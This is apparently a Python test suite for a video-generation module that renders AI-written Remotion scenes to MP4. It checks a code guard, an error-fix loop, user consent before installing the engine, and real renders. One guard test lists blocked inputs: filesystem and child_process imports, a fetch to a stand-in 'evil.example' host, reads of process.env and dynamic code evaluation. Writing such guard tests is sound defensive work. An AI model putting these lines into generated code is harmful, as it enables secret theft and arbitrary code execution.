"""Video Stüdyosu: scene guard, the fix loop, and a real Remotion render to MP4."""
import platform
import shutil
import subprocess
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from core import video_studio as vs

GOOD = """import React from 'react';
import {AbsoluteFill, interpolate, useCurrentFrame, Sequence} from 'remotion';
export const Scene = () => {
  const f = useCurrentFrame();
  return (<AbsoluteFill style={{background: '#02070d', alignItems: 'center', justifyContent: 'center'}}>
    <div style={{color: '#35d4ff', fontSize: 90, opacity: interpolate(f, [0, 15], [0, 1], {extrapolateRight: 'clamp'})}}>SEVİYE 1</div>
    <Sequence from={30}><div style={{position: 'absolute', bottom: 60, color: '#ffb341', fontSize: 40}}>BAŞLA</div></Sequence>
  </AbsoluteFill>);
};
"""
BROKEN = GOOD.replace("useCurrentFrame();", "useCurrentFrame(); const x = notDefinedAnywhere.value;")


class Ask:
    def __init__(self, *replies):
        self.replies = list(replies)
        self.prompts = []

    def __call__(self, prompt):
        self.prompts.append(prompt)
        return "```jsx\n" + self.replies.pop(0) + "\n```"


class GuardTests(unittest.TestCase):
    def test_good_scene_passes(self):
        self.assertEqual(vs.guard_problems(GOOD), [])

    def test_dangerous_code_is_refused(self):
        cases = {
            "import fs from 'fs';": "fs",
            "import x from 'axios';": "axios",
            "const cp = require('child_process');": "require",
            "fetch('https://evil.example/x');": "fetch",
            "window.location = 'x';": "tarayıcı",
            "const s = new Function('return 1');": "Function",
            "const k = process.env.KEY;": "process",
            "const m = import('fs');": "dinamik",
        }
        for line, word in cases.items():
            probs = " | ".join(vs.guard_problems(line + "\n" + GOOD))
            self.assertIn(word, probs, line)

    def test_only_drawn_pictures_may_be_used(self):
        code = GOOD.replace("SEVİYE 1", "<Img src={staticFile('resim1.png')} />")
        self.assertEqual(vs.guard_problems(code, ["resim1.png"]), [])
        self.assertIn("olmayan resim", " ".join(vs.guard_problems(code, [])))

    def test_extract_code(self):
        self.assertIn("export const Scene", vs.extract_code("Here you go:\n```jsx\n" + GOOD + "```"))
        self.assertEqual(vs.extract_code("sorry"), "")

    def test_engine_template_is_pinned(self):
        import json
        pkg = json.loads((vs.TEMPLATE / "package.json").read_text("utf-8"))
        for name, ver in pkg["dependencies"].items():
            self.assertRegex(ver, r"^\d+\.\d+\.\d+$", name)          # exact versions only
        lock = json.loads((vs.TEMPLATE / "package-lock.json").read_text("utf-8"))
        self.assertEqual(lock["packages"][""]["dependencies"], pkg["dependencies"])


class PluginTests(unittest.TestCase):
    def test_no_node_gives_the_free_link_and_installs_nothing(self):
        from plugins import video_studio as plug
        with mock.patch.object(vs, "node_exe", return_value=None), \
                mock.patch.object(vs, "install_engine") as inst:
            out = plug.run({"action": "create", "prompt": "bir oyun fragmanı"})
        self.assertIn("nodejs.org", out)
        inst.assert_not_called()

    def test_engine_install_asks_the_user_first(self):
        from plugins import video_studio as plug
        from core import confirm
        with mock.patch.object(vs, "node_exe", return_value="/usr/bin/node"), \
                mock.patch.object(vs, "engine_ready", return_value=False), \
                mock.patch.object(confirm, "request", return_value="ASKED") as req, \
                mock.patch.object(vs, "install_engine") as inst:
            out = plug.run({"action": "create", "prompt": "intro"})
        self.assertEqual(out, "ASKED")
        self.assertEqual(req.call_args[0][0], "video-engine")
        inst.assert_not_called()

    def test_never_raises(self):
        from plugins import video_studio as plug
        with mock.patch.object(vs, "engine_ready", side_effect=RuntimeError("x")):
            self.assertIn("hata", plug.run({"action": "status"}))


def _can_render():
    if platform.system() != "Linux":
        return False, "uçtan uca render yalnız Linux'ta denenir (süre)"
    if not (vs.node_exe() and vs.npm_exe()):
        return False, "node/npm yok"
    if not vs.browser():
        return False, "tarayıcı yok"
    if not shutil.which("ffprobe"):
        return False, "ffprobe yok"
    return True, ""


@unittest.skipUnless(*_can_render())
class RealRenderTests(unittest.TestCase):
    """npm ci of the shipped lock file, then a real MP4 through Remotion."""

    @classmethod
    def setUpClass(cls):
        cls.t = tempfile.TemporaryDirectory()
        cls.home = Path(cls.t.name)
        ok, msg = vs.install_engine(cls.home, timeout_s=600)
        if not ok:
            raise unittest.SkipTest(f"motor kurulamadı (ağ?): {msg}")

    @classmethod
    def tearDownClass(cls):
        cls.t.cleanup()

    def test_engine_ready_after_install(self):
        self.assertTrue(vs.engine_ready(self.home))

    def test_broken_scene_is_fixed_and_rendered(self):
        ask = Ask(BROKEN, GOOD)
        stages = []
        t0 = time.monotonic()
        res = vs.make("oyun seviye kartı", kind="game", seconds=2, aspect="1:1", home=self.home,
                      ask=ask, stage=stages.append)
        self.assertTrue(res["ok"], res)
        self.assertIn("notDefinedAnywhere", ask.prompts[1])            # the error went back to the model
        self.assertIn("hata düzeltiliyor", stages)
        out = Path(res["path"])
        probe = subprocess.run(["ffprobe", "-v", "error", "-show_entries", "stream=codec_name,width,height",
                                "-show_entries", "format=duration", "-of", "compact", str(out)],
                               capture_output=True, text=True, encoding="utf-8", errors="replace").stdout
        self.assertIn("codec_name=h264", probe)
        self.assertIn("width=1080", probe)
        self.assertIn("duration=2.0", probe)
        self.assertTrue(out.with_suffix(".jsx").is_file())
        print(f"[video] 2 sn 1080x1080 render {time.monotonic() - t0:.1f} sn")

    def test_guard_refusal_never_runs_node(self):
        bad = "import fs from 'fs';\n" + GOOD
        with mock.patch.object(vs, "render") as r:
            res = vs.make("x", seconds=2, home=self.home, ask=Ask(bad, bad))
        r.assert_not_called()
        self.assertFalse(res["ok"])
        self.assertIn("izin verilmeyen", res["note"])


if __name__ == "__main__":
    unittest.main()
